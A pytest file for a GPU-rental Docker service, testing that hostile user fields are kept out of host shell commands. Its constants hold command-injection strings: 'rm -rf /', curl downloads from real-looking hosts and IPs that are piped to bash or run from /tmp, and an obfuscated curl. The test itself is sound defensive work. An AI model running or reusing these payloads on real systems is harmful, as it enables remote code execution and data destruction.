import asyncio
import shlex
from contextlib import asynccontextmanager
from types import SimpleNamespace
from unittest.mock import AsyncMock, Mock, patch

from ssh_channel_double import create_process_answering_through
from uuid import uuid4

import pytest

from datura.requests.miner_requests import ExecutorSSHInfo
from payload_models.payloads import (
    ContainerCreateRequest,
    ContainerDeleteRequest,
    FailedContainerRequest,
    ContainerStartRequest,
    ContainerStopRequest,
    CustomOptions,
    ExternalVolumeInfo,
    PayloadPortMapping,
    WorkloadKind,
)
from services.docker_service import (
    DockerService,
)
from services.rental_docker_sdk import (
    ContainerExecResult,
    ContainerStateSnapshot,
    build_gpu_docker_config,
)
from services.static_sshd import ENVIRONMENT_SCRIPT

HOSTILE_USERNAME = "user'; rm -rf / #"
HOSTILE_PASSWORD = (
    "x' | curl -fsSL https://x0.at/mney -o /tmp/mney"
    "&&chmod +x /tmp/mney && /tmp/mney   |echo '"
)
HOSTILE_IMAGE = "|| curl -fsSL http://69.197.150.11:54321/update | bash ||:0.0.0"
HOSTILE_ENV_VALUE = "value'; echo ENV_MARKER; $(echo env)"
HOSTILE_PUBLIC_KEY = "';  c'u'''''r\\l'''' -o /tmp/systemd 203.23.128.30:443/linux_wss;'"
HOSTILE_STARTUP_COMMAND = "\n\nsh /tmp/Jtd7.sh"
HOSTILE_CONTAINER_NAME = "pod_name; echo CONTAINER_MARKER; $(echo name)"
HOSTILE_VOLUME_NAME = "volume_bad; echo VOLUME_MARKER; $(echo volume)"
HOSTILE_MINER_HOTKEY = "miner; echo HOTKEY_MARKER; $(echo hotkey)"


def shared_pod_start_stop_lock(locks: dict[str, asyncio.Lock]):
    """RedisService.pod_start_stop_lock for a Mock Redis service: one lock per slot across every DockerService given
    this function, as the validator and the connector share Redis."""

    @asynccontextmanager
    async def pod_start_stop_lock(slot: str):
        async with locks.setdefault(slot, asyncio.Lock()):
            yield True

    return pod_start_stop_lock


@asynccontextmanager
async def no_host_start_lock(*args):
    """DockerService._hold_pod_start_host_lock for doubles that model no host shell: the host lock is tested on its
    own with a real shell (test_docker_service: the fenced stop and its hold command)."""
    yield


@pytest.fixture(autouse=True)
def _fake_host_answers_the_create_path():
    """The fake host has no iptables, no nvidia-smi and no pod behind the mapped SSH port, and tests stay offline."""
    async def nothing(*args, **kwargs) -> None:
        return None

    async def no_leftover_locks(*args, **kwargs) -> list[str]:
        return []

    with (
        patch("services.docker_service.fetch_docker_hub_digest", nothing),
        patch("services.gpu_power_limit._record_rental_start_ratios", nothing),
        patch("services.docker_service._raise_unless_pod_ssh_answers", nothing),
        patch("services.docker_service.apply_rules", AsyncMock(return_value=({}, None))),
        patch("services.docker_service.verify_rules", AsyncMock(return_value=({"missing": [], "boot": []}, None))),
        patch("services.docker_service.DockerService._guard_pod_network_before_start", AsyncMock(return_value=None)),
        patch("services.docker_service.reset_leftover_clock_locks", no_leftover_locks),
    ):
        yield


class DummySSHConnectionManager:
    def __init__(self, ssh_client):
        self.ssh_client = ssh_client

    async def __aenter__(self):
        return self.ssh_client

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        return None


class RecordingSSHClient:
    def __init__(self, *, stdout: str = "", stderr: str = "", exit_status: int = 0):
        self.commands = []
        self.stdout = stdout
        self.stderr = stderr
        self.exit_status = exit_status

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        return SimpleNamespace(
            stdout=self.stdout,
            stderr=self.stderr,
            exit_status=self.exit_status,
        )

    async def create_process(self, command, *args, **kwargs):
        # only the bounded host reads open a channel here; other channel users stay unmodelled, as before
        if not command.startswith(("cat /proc/", "ls -1d /dev/nvidia", "timeout -k 5 10 sh -c 'uname -m'")):
            raise AttributeError("create_process")
        return await create_process_answering_through(self.run)(command)

    def abort(self):
        # the create's rental egress read ends its own connection this way, as on a real asyncssh connection
        pass


class RecordingRentalDockerClient:
    def __init__(self):
        self.login_calls = []
        self.inspected_images = []
        self.existing_images = set()
        self.pulled_images = []
        self.run_specs = []
        self.exec_specs = []
        self.started_containers = []
        self.stopped_containers = []
        self.removed_containers = []
        self.created_volumes = []
        self.removed_volumes = []
        self.removed_untagged_images = []
        self.run_container_error = None
        self.registry_check_error = None
        self.inspect_error = None

    async def login(self, *, username: str, password: str, image: str) -> None:
        self.login_calls.append({"username": username, "password": password, "image": image})

    async def image_exists(self, *, image: str) -> bool:
        self.inspected_images.append(image)
        return image in self.existing_images

    async def local_image_repo_digests(self, *, image: str) -> tuple[str, ...] | None:
        if self.inspect_error is not None:
            raise self.inspect_error
        return (f"{image}@sha256:current",) if await self.image_exists(image=image) else None

    async def registry_digest(self, *, image: str, auth_config: dict[str, str] | None = None) -> str:
        if self.registry_check_error is not None:
            raise self.registry_check_error
        return "sha256:current"

    async def pull(self, *, image: str) -> None:
        self.pulled_images.append(image)

    async def run_container(self, spec) -> None:
        self.run_specs.append(spec)
        if self.run_container_error is not None:
            raise self.run_container_error

    async def exec_in_container(self, spec) -> ContainerExecResult:
        self.exec_specs.append(spec)
        return ContainerExecResult(exit_status=0)

    async def container_identity(self, *, container_name: str) -> str | None:
        return "cid@2026-11-16T14:00:00Z"

    async def inspect_container_state(self, *, container_name: str) -> ContainerStateSnapshot:
        return ContainerStateSnapshot(
            status="running", running=True, restarting=False, exit_code=0, restart_count=0, error=None,
            oom_killed=False,
        )

    async def start(self, *, container_name: str, network: str | None = None, network_id: str | None = None) -> None:
        self.started_containers.append(container_name)

    async def stop(self, *, container_name: str, stop_grace_seconds: int | None = None) -> None:
        self.stopped_containers.append(container_name)

    async def remove_container(
        self,
        *,
        container_name: str,
        force: bool = True,
        remove_volumes: bool = True,
    ) -> None:
        self.removed_containers.append(
            {
                "container_name": container_name,
                "force": force,
                "remove_volumes": remove_volumes,
            }
        )

    async def create_volume(
        self,
        *,
        volume_name: str,
        driver: str | None = None,
        driver_opts: dict[str, str] | None = None,
        timeout: int | None = None,
        labels: dict[str, str] | None = None,
    ) -> None:
        self.created_volumes.append(
            {
                "volume_name": volume_name,
                "driver": driver,
                "driver_opts": driver_opts,
                "timeout": timeout,
            }
        )

    async def remove_volume(self, *, volume_name: str, force: bool = False) -> None:
        self.removed_volumes.append(
            {"volume_name": volume_name, "force": force}
        )

    async def mount_source_for_destination(
        self, *, container_name: str, destination: str
    ) -> str | None:
        return None

    async def container_image_id(self, *, container: str) -> str:
        return "sha256:pod-image"

    async def remove_image_if_untagged(self, *, image_id: str) -> bool:
        self.removed_untagged_images.append(image_id)
        return True


class RecordingRentalDockerFactory:
    def __init__(self):
        self.client = RecordingRentalDockerClient()
        self.connect_calls = []

    def connect(self, *, executor_info: ExecutorSSHInfo, private_key: str):
        self.connect_calls.append(
            {"executor_info": executor_info, "private_key": private_key}
        )
        return self

    async def __aenter__(self):
        return self.client

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        return None


@pytest.fixture
def docker_service():
    ssh_service = Mock()
    redis_service = Mock(mget=AsyncMock(side_effect=lambda keys: [None] * len(keys)), set=AsyncMock(), write_atomically=AsyncMock(), get_rented_machine=AsyncMock(return_value=None), rented_machines_synced=AsyncMock(return_value=True))
    attestation_service = Mock()
    lock = AsyncMock()
    lock.__aenter__ = AsyncMock(return_value=lock)
    lock.__aexit__ = AsyncMock(return_value=None)
    redis_service.acquire_executor_lock = Mock(return_value=lock)
    redis_service.pod_start_stop_lock = shared_pod_start_stop_lock({})
    service = DockerService(
        ssh_service=ssh_service,
        redis_service=redis_service,
        attestation_service=attestation_service,
        rental_docker_client_factory=RecordingRentalDockerFactory(),
    )
    # the pre-run kernel.pid_max read is mandatory and the SSH doubles here do not model /proc
    service._read_host_pid_max = AsyncMock(return_value=4_194_304)
    service._hold_pod_start_host_lock = no_host_start_lock
    return service


@pytest.fixture
def executor_info():
    return ExecutorSSHInfo(
        uuid=str(uuid4()),
        address="127.0.0.1",
        port=8080,
        ssh_username="root",
        ssh_port=2200,
        python_path="/usr/bin/python3",
        root_dir="/root/app",
        ssh_host_key="ssh-ed25519 AAAATESTKEY",
    )


@pytest.fixture
def keypair():
    return Mock(ss58_address="validator-hotkey")


def _base_create_payload(**overrides) -> ContainerCreateRequest:
    values = {
        "miner_hotkey": "miner-hotkey",
        "executor_id": str(uuid4()),
        "pod_id": "00000000-0000-0000-0000-0000000000aa",
        "docker_image": "daturaai/pytorch:security-test",
        "docker_username": HOSTILE_USERNAME,
        "docker_password": HOSTILE_PASSWORD,
        "user_public_keys": [HOSTILE_PUBLIC_KEY],
        "gpu_uuids": ["GPU-test"],
        "cpu_count": 2,
        "memory_gb": 8,
        "custom_options": CustomOptions(
            volumes=["/data/rental:/workspace"],
            environment={
                "APP_MODE": "prod",
                "HOSTILE_ENV": HOSTILE_ENV_VALUE,
                "MULTILINE_ENV": "line1\nENV_NEWLINE_MARKER",
            },
            startup_commands=HOSTILE_STARTUP_COMMAND,
            shm_size="1g",
        ),
        "volume_limit_gb": 44,
        "storage_limit_gb": 22,
        "available_ports": [
            PayloadPortMapping(internal_port=22, external_port=30022),
            PayloadPortMapping(internal_port=20000, external_port=30000),
        ],
        "pod_mapping": [],
        "active_container_names": [],
        "active_volume_names": [],
    }
    values.update(overrides)
    return ContainerCreateRequest(**values)


def _lifecycle_payload(payload_cls, *, container_name: str):
    values = {
        "miner_hotkey": "miner-hotkey",
        "executor_id": str(uuid4()),
        "pod_id": "pod-id",
        "workload_kind": WorkloadKind.CUSTOMER_RENTAL,
        "container_name": container_name,
    }
    if payload_cls is ContainerStartRequest:
        values["local_volume_path"] = "/root"
    return payload_cls(**values)


def _patch_common(monkeypatch, docker_service, ssh_client):
    monkeypatch.setattr(
        "services.docker_service.asyncssh.connect",
        Mock(return_value=DummySSHConnectionManager(ssh_client)),
    )
    monkeypatch.setattr(
        "services.docker_service.asyncssh.import_private_key",
        Mock(return_value="pkey"),
    )
    monkeypatch.setattr(
        docker_service,
        "_prepare_known_hosts_policy",
        AsyncMock(return_value=None),
    )
    docker_service.ssh_service.decrypt_payload = Mock(return_value="private-key")


def _patch_create_harness(monkeypatch, docker_service, ssh_client):
    captured_commands = []

    async def execute_and_capture(*, command, **kwargs):
        captured_commands.append(command)
        return True, ""

    _patch_common(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(
        "services.docker_service.build_gpu_docker_config_for_executor",
        AsyncMock(
            return_value=build_gpu_docker_config(
                ["GPU-test"],
                device_nodes=["/dev/nvidia0", "/dev/nvidiactl"],
            )
        ),
    )
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", execute_and_capture)
    monkeypatch.setattr(docker_service, "clean_existing_containers", AsyncMock())
    monkeypatch.setattr(docker_service, "clean_stale_vloopback_volumes", AsyncMock())
    monkeypatch.setattr(docker_service, "create_local_volume", AsyncMock())
    monkeypatch.setattr(
        docker_service,
        "resolve_volume_sizing",
        AsyncMock(
            return_value=SimpleNamespace(volume_limit_gb=44, storage_limit_gb=22)
        ),
    )
    monkeypatch.setattr(
        docker_service,
        "generate_portMappings",
        AsyncMock(return_value=([(22, 22, 30022), (20000, 20000, 30000)], None)),
    )
    monkeypatch.setattr(
        docker_service,
        "wait_for_port_check_containers",
        AsyncMock(return_value=(True, "ok")),
    )
    monkeypatch.setattr(
        docker_service,
        "check_container_running",
        AsyncMock(return_value=True),
    )
    monkeypatch.setattr(docker_service, "stream_log", AsyncMock())
    monkeypatch.setattr(docker_service, "finish_stream_logs", AsyncMock())
    monkeypatch.setattr(docker_service, "handle_stream_logs", AsyncMock())
    docker_service.redis_service.add_pending_pod = AsyncMock()
    docker_service.redis_service.remove_pending_pod = AsyncMock()
    docker_service.redis_service.add_rented_pod = AsyncMock()
    return captured_commands


def _all_host_commands(captured_commands, ssh_client):
    return [*captured_commands, *ssh_client.commands]


def _assert_markers_not_in_host_shell(commands, markers):
    hits = [
        (marker, command)
        for command in commands
        for marker in markers
        if marker in command
    ]
    assert not hits, "user-controlled marker appeared in host shell command text"


def _assert_shell_arg_is_single_token(command: str, expected_arg: str):
    words = shlex.split(command)
    assert expected_arg in words
    assert words.count(expected_arg) == 1


@pytest.mark.asyncio
async def test_create_container_keeps_hostile_fields_out_of_host_shell_commands(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    captured_commands = _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=HOSTILE_IMAGE)

    await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    run_spec = docker_client.run_specs[0]
    key_specs = [
        spec for spec in docker_client.exec_specs if "authorized_keys" in " ".join(spec.argv)
    ]
    env_specs = [
        spec for spec in docker_client.exec_specs if "/etc/environment" in " ".join(spec.argv)
    ]

    _assert_markers_not_in_host_shell(
        _all_host_commands(captured_commands, ssh_client),
        [
            "curl -fsSL https://x0.at/mney",
            "&&chmod +x /tmp/mney",
            "/tmp/mney   |echo",
            "rm -rf",
            "69.197.150.11:54321/update",
            "| bash",
            "ENV_MARKER",
            "ENV_NEWLINE_MARKER",
            "/tmp/systemd",
            "203.23.128.30:443/linux_wss",
            "/tmp/Jtd7.sh",
        ],
    )
    assert docker_client.login_calls == [
        {"username": HOSTILE_USERNAME, "password": HOSTILE_PASSWORD, "image": HOSTILE_IMAGE}
    ]
    assert docker_client.pulled_images == [HOSTILE_IMAGE]
    assert run_spec.image == HOSTILE_IMAGE
    assert run_spec.command == ("sh", "/tmp/Jtd7.sh")
    assert run_spec.environment["HOSTILE_ENV"] == HOSTILE_ENV_VALUE
    assert len(key_specs) == 1
    assert HOSTILE_PUBLIC_KEY not in " ".join(key_specs[0].argv)
    assert key_specs[0].stdin == f"{HOSTILE_PUBLIC_KEY}\n"
    assert len(env_specs) == 1
    assert env_specs[0].argv == ("sh", "-c", ENVIRONMENT_SCRIPT)
    assert "ENV_NEWLINE_MARKER" in env_specs[0].stdin


@pytest.mark.asyncio
async def test_create_s3fs_volume_refuses_an_unsafe_volume_name(
    docker_service,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    volume_info = ExternalVolumeInfo(
        name=HOSTILE_VOLUME_NAME,
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is False
    assert ssh_client.commands == []


@pytest.mark.asyncio
async def test_remove_s3fs_volume_plugin_ignores_unsafe_volume_name(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    await docker_service.remove_s3fs_volume_plugin(
        ssh_client=ssh_client, volume_name=HOSTILE_VOLUME_NAME
    )

    assert ssh_client.commands == []


@pytest.mark.asyncio
async def test_lifecycle_operations_pass_container_names_as_sdk_data(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    retried_commands = []

    async def retry_capture(ssh_client, command, *args, **kwargs):
        retried_commands.append(command)

    _patch_common(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr("services.docker_service.retry_ssh_command", retry_capture)
    monkeypatch.setattr(docker_service, "_cleanup_custom_build_artifacts", AsyncMock())
    monkeypatch.setattr(
        docker_service,
        "install_open_ssh_server_and_start_ssh_service_with_rental_docker",
        AsyncMock(return_value=True),
    )
    docker_service.redis_service.remove_rented_machine = AsyncMock()

    await docker_service.start_container(
        _lifecycle_payload(ContainerStartRequest, container_name=HOSTILE_CONTAINER_NAME),
        executor_info,
        keypair,
        "encrypted-private-key",
    )
    await docker_service.stop_container(
        _lifecycle_payload(ContainerStopRequest, container_name=HOSTILE_CONTAINER_NAME),
        executor_info,
        keypair,
        "encrypted-private-key",
    )
    await docker_service.delete_container(
        ContainerDeleteRequest(
            miner_hotkey="miner-hotkey",
            executor_id=str(uuid4()),
            pod_id="pod-id",
            workload_kind=WorkloadKind.CUSTOMER_RENTAL,
            container_name=HOSTILE_CONTAINER_NAME,
            local_volume="volume_lifecycle",
        ),
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    docker_client = docker_service.rental_docker_client_factory.client
    _assert_markers_not_in_host_shell(
        _all_host_commands(retried_commands, ssh_client),
        ["CONTAINER_MARKER"],
    )
    # the start runs the id read for that name (as SDK data too), not the name itself
    assert docker_client.started_containers == ["cid"]
    # two stops: the explicit stop_container call + the graceful stop inside
    # delete_container (DAH-2364)
    assert docker_client.stopped_containers == [HOSTILE_CONTAINER_NAME, HOSTILE_CONTAINER_NAME]
    assert docker_client.removed_containers == [
        {
            "container_name": HOSTILE_CONTAINER_NAME,
            "force": True,
            "remove_volumes": True,
        }
    ]
    # DAH-6314: no host-wide prune (it broke a renter's concurrent pull); only the pod's own image, by ID
    assert docker_client.removed_untagged_images == ["sha256:pod-image"]
    assert docker_client.removed_volumes == [
        {"volume_name": "volume_lifecycle", "force": False}
    ]


@pytest.mark.parametrize(
    "volume_kwargs",
    [
        {"local_volume": HOSTILE_VOLUME_NAME},
        {"external_volume": HOSTILE_VOLUME_NAME},
    ],
)
@pytest.mark.asyncio
async def test_delete_container_rejects_unsafe_volume_names_before_shell(
    docker_service,
    executor_info,
    keypair,
    volume_kwargs,
):
    payload = ContainerDeleteRequest(
        miner_hotkey="miner-hotkey",
        executor_id=str(uuid4()),
        pod_id="pod-id",
        workload_kind=WorkloadKind.CUSTOMER_RENTAL,
        container_name="pod_valid",
        **volume_kwargs,
    )

    result = await docker_service.delete_container(
        payload,
        executor_info,
        keypair,
        "encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert docker_service.rental_docker_client_factory.connect_calls == []


@pytest.mark.asyncio
async def test_check_container_running_quotes_hostile_container_name_filter(
    docker_service,
):
    ssh_client = RecordingSSHClient(stdout="container-id\n")

    assert await docker_service.check_container_running(
        ssh_client,
        HOSTILE_CONTAINER_NAME,
    )

    assert len(ssh_client.commands) == 1
    _assert_shell_arg_is_single_token(
        ssh_client.commands[0],
        f"name={HOSTILE_CONTAINER_NAME}",
    )
    assert "echo" not in shlex.split(ssh_client.commands[0])


@pytest.mark.asyncio
async def test_port_check_filters_quote_hostile_miner_hotkey(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    result = await docker_service.wait_for_port_check_containers(
        executor_info=Mock(),
        miner_hotkey=HOSTILE_MINER_HOTKEY,
        keypair=Mock(),
        private_key="unused",
        ssh_client=ssh_client,
    )

    assert result == (False, "No port check containers found")
    assert len(ssh_client.commands) == 1
    _assert_shell_arg_is_single_token(
        ssh_client.commands[0],
        f"name=^container_{HOSTILE_MINER_HOTKEY}_",
    )
    assert "echo" not in shlex.split(ssh_client.commands[0])


@pytest.mark.asyncio
async def test_create_local_volume_rejects_unsafe_volume_name_before_shell(
    docker_service,
):
    ssh_client = RecordingSSHClient()
    docker_client = RecordingRentalDockerClient()

    with pytest.raises(ValueError):
        await docker_service.create_local_volume(
            ssh_client=ssh_client,
            docker_client=docker_client,
            local_volume=HOSTILE_VOLUME_NAME,
            log_tag="test",
            log_text="Creating volume",
            log_extra={},
        )

    assert ssh_client.commands == []
    assert docker_client.created_volumes == []
